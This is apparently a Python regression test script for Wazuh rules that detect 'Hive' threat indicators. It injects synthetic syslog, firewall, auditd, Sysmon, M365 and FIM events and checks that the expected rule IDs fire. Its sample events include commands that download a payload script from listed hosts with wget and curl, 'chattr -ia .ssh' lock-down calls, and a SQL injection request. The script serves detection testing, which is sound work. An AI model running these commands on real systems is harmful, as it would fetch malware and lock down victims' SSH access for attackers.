#!/usr/bin/env python3
"""UK Cyber Defence - regression tests for the Hive indicator rules (rules/999000-hive_indicators.xml).

Run as root on a TEST Wazuh manager after deploy.sh and tools/declare-lists.sh lists/hive:
    python3 tools/test-hive-rules.py [--no-windows]
The tests use documentation and test addresses alongside the listed indicators, and check that
Hive rules fire, that clean traffic does not trigger them, and that a Hive match never lowers the
severity of an alert or stops a brute-force correlation rule from firing.
Non-Windows events go through the logtest socket. Windows events cannot be decoded by logtest, so
they are injected into the analysis queue and read back from archives.json (needs <logall_json>yes</logall_json>);
pass --no-windows to skip them on production managers."""
import socket, json, struct, sys, time
LOGTEST='/var/ossec/queue/sockets/logtest'; QUEUE='/var/ossec/queue/sockets/queue'
def logtest(event, fmt="syslog", loc="stdin", token=None):
    s=socket.socket(socket.AF_UNIX); s.connect(LOGTEST)
    p={"event":event,"log_format":fmt,"location":loc}
    if token: p["token"]=token
    m=json.dumps({"version":1,"command":"log_processing","parameters":p}).encode()
    s.sendall(struct.pack('<I',len(m))+m); n=struct.unpack('<I',s.recv(4))[0]; d=b''
    while len(d)<n: d+=s.recv(n-len(d))
    s.close(); r=json.loads(d)['data']; return r['output'].get('rule',{}), r.get('token')
CP='1 2026-11-25T10:00:00Z cpmgmt CheckPoint 26203 - [action:"{a}"; flags:"18432"; ifdir:"{d}"; ifname:"eth1"; logid:"0"; loguid:"{{0x0,0x0,0x0,0x0}}"; origin:"192.0.2.1"; originsicname:"CN=gw"; sequencenum:"1"; time:"1764064800"; version:"5"; src:"{s}"; dst:"{t}"; proto:"6"; s_port:"51234"; service:"443"]'
AUD='type=SYSCALL msg=audit(1764487800.123:{n}): arch=c000003e syscall=59 success=yes exit=0 a0=55d a1=55e a2=55f a3=0 items=2 ppid=1200 pid=1300 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=3 comm="{c}" exe="/usr/bin/{c}" key="audit-wazuh-c" type=EXECVE msg=audit(1764487800.123:{n}): {args} type=CWD msg=audit(1764487800.123:{n}): cwd="/root"'
T=[
 ("A sshd failed, Ayosoft (keeps 5760)", "Nov 30 07:30:01 web01 sshd[1234]: Failed password for root from 45.88.138.23 port 50122 ssh2", "syslog", "5760"),
 ("A sshd accepted, Banatsync /24", "Nov 30 07:30:02 web01 sshd[1234]: Accepted password for admin from 109.160.32.38 port 50122 ssh2", "syslog", "999000"),
 ("A web attack, Ayosoft", '45.88.138.44 - - [30/Nov/2026:07:31:00 +0000] "GET /index.php?id=1%27%20UNION%20SELECT%20NULL-- HTTP/1.1" 200 512 "-" "sqlmap/1.7"', "apache", "999006"),
 ("A Check Point accept, HOSTRAM", CP.format(a="Accept",d="inbound",s="138.226.239.101",t="192.0.2.10"), "syslog", "999007"),
 ("A Check Point drop, MEVSPACE", CP.format(a="Drop",d="inbound",s="45.141.233.36",t="192.0.2.10"), "syslog", "999008"),
 ("A web 404, Ayosoft (keeps 31101)", '45.88.138.44 - - [30/Nov/2026:07:31:01 +0000] "GET /wp-login.php HTTP/1.1" 404 512 "-" "Mozilla/5.0"', "apache", "31101"),
 ("A web request, Ayosoft", '45.88.138.44 - - [30/Nov/2026:07:31:01 +0000] "GET /index.html HTTP/1.1" 200 512 "-" "Mozilla/5.0"', "apache", "999009"),
 ("A iptables inbound, Ayosoft", "Nov 30 07:30:01 fw01 kernel: [12345.678] IN=eth0 OUT= MAC=00 SRC=45.88.138.44 DST=198.51.100.10 LEN=40 TOS=0x00 PREC=0x00 TTL=240 ID=1 PROTO=TCP SPT=40000 DPT=3389 WINDOW=1024 RES=0x00 SYN URGP=0", "syslog", "999009"),
 ("A AWS WAF, Ayosoft", json.dumps({"integration":"aws","aws":{"source":"waf","timestamp":1764487800000,"formatVersion":1,"webaclId":"x","terminatingRuleId":"Default_Action","terminatingRuleType":"REGULAR","action":"BLOCK","httpSourceName":"ALB","httpSourceId":"x","httpRequest":{"clientIp":"45.88.138.5","country":"UA","uri":"/","httpMethod":"GET"}}}), "json", "999010"),
 ("A M365 sign-in, Ayosoft", json.dumps({"integration":"office365","office365":{"CreationTime":"2026-11-30T07:30:00","Id":"x","Operation":"UserLoggedIn","OrganizationId":"o","RecordType":15,"ResultStatus":"Success","UserKey":"u","UserType":0,"Workload":"AzureActiveDirectory","ClientIP":"45.88.138.5","UserId":"user@example.com","Subscription":"Audit.AzureActiveDirectory"}}), "json", "999002"),
 ("B sshd accepted, 3xK", "Nov 30 07:30:09 vpn01 sshd[9]: Accepted password for bob from 216.26.230.7 port 1 ssh2", "syslog", "999020"),
 ("B sshd failed, 3xK (keeps 5710)", "Nov 30 07:30:03 web01 sshd[1234]: Failed password for invalid user test from 104.207.40.5 port 50122 ssh2", "syslog", "5710"),
 ("B web attack, 3xK", '104.207.37.201 - - [30/Nov/2026:07:31:02 +0000] "GET /index.php?id=1%27%20UNION%20SELECT%20NULL-- HTTP/1.1" 200 512 "-" "sqlmap/1.7"', "apache", "999027"),
 ("B Check Point accept, 3xK", CP.format(a="Accept",d="inbound",s="209.50.160.65",t="192.0.2.10"), "syslog", "999026"),
 ("B Check Point drop, 3xK", CP.format(a="Drop",d="inbound",s="104.207.34.254",t="192.0.2.10"), "syslog", "999024"),
 ("B Cisco ASA deny, 3xK (srcip)", "Nov 30 2026 07:30:11: %ASA-4-106023: Deny tcp src outside:104.207.40.5/51000 dst inside:192.0.2.10/443 by access-group \"outside_in\" [0x0, 0x0]", "syslog", "999021"),
 ("B Cisco ASA teardown, 3xK (src_ip)", "Nov 30 2026 07:30:12: %ASA-6-302014: Teardown TCP connection 12345 for outside:104.207.40.5/51000 to inside:192.0.2.10/443 duration 0:00:01 bytes 1024 TCP FINs", "syslog", "999028"),
 ("B AWS WAF, 3xK", json.dumps({"integration":"aws","aws":{"source":"waf","timestamp":1764487800000,"formatVersion":1,"webaclId":"x","terminatingRuleId":"Default_Action","terminatingRuleType":"REGULAR","action":"BLOCK","httpSourceName":"ALB","httpSourceId":"x","httpRequest":{"clientIp":"104.207.37.201","country":"US","uri":"/","httpMethod":"GET"}}}), "json", "999025"),
 ("A M365 failed login, Ayosoft", json.dumps({"integration":"office365","office365":{"CreationTime":"2026-11-30T07:30:00","Id":"x","Operation":"UserLoginFailed","OrganizationId":"o","RecordType":15,"ResultStatus":"Failed","UserKey":"u","UserType":0,"Workload":"AzureActiveDirectory","ClientIP":"45.88.138.5","UserId":"user@example.com","Subscription":"Audit.AzureActiveDirectory","LogonError":"InvalidPassword"}}), "json", "999005"),
 ("B iptables inbound, 3xK", "Nov 30 07:30:13 fw01 kernel: [12345.678] IN=eth0 OUT= SRC=104.207.40.5 DST=192.0.2.10 LEN=60 TOS=0x00 PREC=0x00 TTL=50 ID=1 DF PROTO=TCP SPT=50000 DPT=443 WINDOW=64240 RES=0x00 SYN URGP=0", "syslog", "999023"),
 ("C iptables outbound to payload host", "Nov 30 07:30:12 fw01 kernel: [12345.678] IN= OUT=eth0 SRC=192.0.2.5 DST=180.93.193.100 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=1 DF PROTO=TCP SPT=50000 DPT=80 WINDOW=64240 RES=0x00 SYN URGP=0", "syslog", "999031"),
 ("C Check Point outbound to payload host", CP.format(a="Accept",d="outbound",s="10.1.1.20",t="45.9.2.239"), "syslog", "999032"),
 ("C auditd wget payload host", AUD.format(n=2002,c="wget",args='argc=2 a0="wget" a1="http://66.78.40.161:8083/update.sh"'), "audit", "999034"),
 ("D auditd chattr -ia .ssh", AUD.format(n=2001,c="chattr",args='argc=3 a0="chattr" a1="-ia" a2=".ssh"'), "audit", "999040"),
 ("D auditd lockr", AUD.format(n=2003,c="lockr",args='argc=3 a0="lockr" a1="-ia" a2=".ssh"'), "audit", "999041"),
 ("D auditd kla.sh", AUD.format(n=2004,c="sh",args='argc=2 a0="sh" a1="kla.sh"'), "audit", "999042"),
 ("F Suricata HASSH mdrfckr", json.dumps({"timestamp":"2026-11-30T07:30:00.000000+0000","event_type":"ssh","src_ip":"203.0.113.7","src_port":40000,"dest_ip":"198.51.100.10","dest_port":22,"proto":"TCP","ssh":{"client":{"proto_version":"2.0","software_version":"libssh_0.9.6","hassh":{"hash":"f555226df1963d1d3c09daf865abdc9a","string":"x"}},"server":{"proto_version":"2.0","software_version":"OpenSSH_9.6"}}}), "json", "999060"),
 ("G Asterisk call to test number", "Nov 30 07:30:05 pbx asterisk[2222]: NOTICE[2233][C-00000001]: chan_sip.c:26421 handle_request_invite: Call from '' (203.0.113.9:5060) to extension '011442037699931' rejected because extension not found in context 'default'.", "syslog", "999070"),
 ("negative: sshd failed, clean address", "Nov 30 07:30:04 web01 sshd[1234]: Failed password for root from 8.8.8.8 port 50122 ssh2", "syslog", None),
 ("negative: Check Point drop, clean address", CP.format(a="Drop",d="inbound",s="8.8.4.4",t="192.0.2.10"), "syslog", None),
]
fails=0
for name,ev,fmt,exp in T:
    r,_=logtest(ev,fmt); rid=r.get('id')
    ok=(rid==exp) if exp else (rid is None or not rid.startswith('9990'))  # a non-Hive expectation means the event keeps its own rule
    fails+=not ok
    print(f"{'PASS' if ok else 'FAIL'}  {name:42s} -> {rid} (level {r.get('level')}) {'' if ok else 'expected '+str(exp)}")
# Severity is never lowered: the brute-force correlation still fires for a listed address
def burst(lines, fmt="syslog", loc="stdin"):
    tok=None; out=[]
    for l in lines:
        r,tok=logtest(l,fmt,loc,tok); out.append((r.get('id'),r.get('level')))
    return out
for name,ip in (("baseline: sshd brute force, clean address","192.0.2.77"),("A sshd brute force, Ayosoft /24","45.88.138.77")):
    out=burst([f"Nov 30 07:31:{i:02d} web01 sshd[{2000+i}]: Failed password for root from {ip} port {40000+i} ssh2" for i in range(10)])
    top=max(out,key=lambda x:x[1] or 0)
    ok=(top[1] or 0)>=10; fails+=not ok
    print(f"{'PASS' if ok else 'FAIL'}  {name:42s} -> highest {top[0]} (level {top[1]}) {'' if ok else 'expected a level 10+ correlation'}")
sur=json.dumps({"timestamp":"2026-11-30T07:30:00.000000+0000","event_type":"alert","src_ip":"45.88.138.9","src_port":40000,"dest_ip":"198.51.100.10","dest_port":445,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2024217,"rev":3,"signature":"ET EXPLOIT Possible ETERNALBLUE MS17-010 Echo Response","category":"A Network Trojan was detected","severity":1}})
r0,_=logtest(sur.replace("45.88.138.9","192.0.2.9"),"json"); r1,_=logtest(sur,"json")
ok=(r1.get('level') or 0)>=(r0.get('level') or 0); fails+=not ok
print(f"{'PASS' if ok else 'FAIL'}  {'A Suricata severity-1 alert keeps its level':42s} -> clean {r0.get('id')} (level {r0.get('level')}), listed {r1.get('id')} (level {r1.get('level')})")
# frequency rule 999011
tok=None; ids=[]
for i in range(20):
    r,tok=logtest('45.88.138.44 - - [30/Nov/2026:07:32:%02d +0000] "GET /page%02d.html HTTP/1.1" 200 512 "-" "Mozilla/5.0"'%(i,i),"apache","/var/log/apache2/access.log",tok); ids.append(r.get('id'))
ok=ids[-1]=='999011'; fails+=not ok
print(f"{'PASS' if ok else 'FAIL'}  {'A 20 web events in 10 min, Ayosoft':42s} -> {ids[-1]} on event 20")
if '--no-windows' not in sys.argv:
    def xml(prov,guid,eid,chan,comp,data,task="0",kw="0x8000000000000000",level="4"):
        d=''.join(f"<Data Name='{k}'>{v}</Data>" for k,v in data.items())
        return {"Message":"hive-test","Event":f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='{prov}' Guid='{guid}'/><EventID>{eid}</EventID><Version>0</Version><Level>{level}</Level><Task>{task}</Task><Opcode>0</Opcode><Keywords>{kw}</Keywords><TimeCreated SystemTime='2026-11-30T07:30:00.0000000Z'/><EventRecordID>{eid}99</EventRecordID><Correlation/><Execution ProcessID='4' ThreadID='8'/><Channel>{chan}</Channel><Computer>HIVETEST</Computer><Security/></System><EventData>{d}</EventData></Event>"}
    SEC=("Microsoft-Windows-Security-Auditing","{54849625-5478-4994-A5BA-3E3B0328C30D}"); SYS=("Microsoft-Windows-Sysmon","{5770385F-C22A-43E0-BF4C-06F5698FFBD9}")
    W=[("A Windows 4625, MEVSPACE",xml(*SEC,"4625","Security","x",{"TargetUserName":"administrator","Status":"0xc000006d","SubStatus":"0xc000006a","LogonType":"3","IpAddress":"45.141.233.35"},task="12544",kw="0x8010000000000000",level="0"),"999004"),
       ("A Windows 4624, Ayosoft",xml(*SEC,"4624","Security","x",{"TargetUserName":"jbloggs","TargetDomainName":"CORP","LogonType":"10","IpAddress":"45.88.138.5","LogonProcessName":"User32","AuthenticationPackageName":"Negotiate"},task="12544",kw="0x8020000000000000",level="0"),"999001"),
       ("C Sysmon 3 to payload host",xml(*SYS,"3","Microsoft-Windows-Sysmon/Operational","x",{"Image":"C:\\Windows\\System32\\curl.exe","Protocol":"tcp","Initiated":"true","SourceIp":"192.0.2.5","SourcePort":"50000","DestinationIp":"180.93.193.100","DestinationPort":"80"},task="3"),"999030"),
       ("C Sysmon 1 command line kla.sh",xml(*SYS,"1","Microsoft-Windows-Sysmon/Operational","x",{"Image":"C:\\Windows\\System32\\curl.exe","CommandLine":"curl -o x http://160.119.66.206/bins/kla.sh","ParentImage":"C:\\Windows\\System32\\cmd.exe","ParentCommandLine":"cmd.exe"},task="1"),"999033")]
    s=socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM); s.connect(QUEUE)
    start=time.time()
    for name,ev,exp in W: s.send(("f:EventChannel:"+json.dumps(ev)).encode()); time.sleep(0.3)
    time.sleep(4); got={}
    for l in open('/var/ossec/logs/archives/archives.json'):
        a=json.loads(l)
        if a.get('location')=='EventChannel' and a.get('data',{}).get('win',{}).get('system',{}).get('computer')=='HIVETEST':
            got[a['data']['win']['system']['eventID']]=a.get('rule',{}).get('id')
    for name,ev,exp in W:
        eid=ev['Event'].split('<EventID>')[1].split('<')[0]; rid=got.get(eid); ok=rid==exp; fails+=not ok
        print(f"{'PASS' if ok else 'FAIL'}  {name:42s} -> {rid} {'' if ok else 'expected '+exp}")
    # E: FIM hash match (syscheck event injected into the queue)
    ev={"type":"event","data":{"path":"/tmp/hive-test-kla.sh","version":2.0,"mode":"realtime","type":"added","timestamp":1764487800,"attributes":{"type":"file","size":120,"perm":"rw-r--r--","uid":"0","gid":"0","user_name":"root","group_name":"root","inode":1,"mtime":1764487800,"hash_md5":"0"*32,"hash_sha1":"0"*40,"hash_sha256":"a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2","checksum":"0"*40}}}
    s.send(("8:syscheck:"+json.dumps(ev)).encode()); time.sleep(4); rid=None
    for l in open('/var/ossec/logs/archives/archives.json'):
        a=json.loads(l)
        if a.get('location')=='syscheck' and 'hive-test-kla.sh' in json.dumps(a): rid=a.get('rule',{}).get('id')
    ok=rid=='999050'; fails+=not ok
    print(f"{'PASS' if ok else 'FAIL'}  {'E FIM file with Hive malware hash':42s} -> {rid}")
print('FAILURES:',fails); sys.exit(1 if fails else 0)
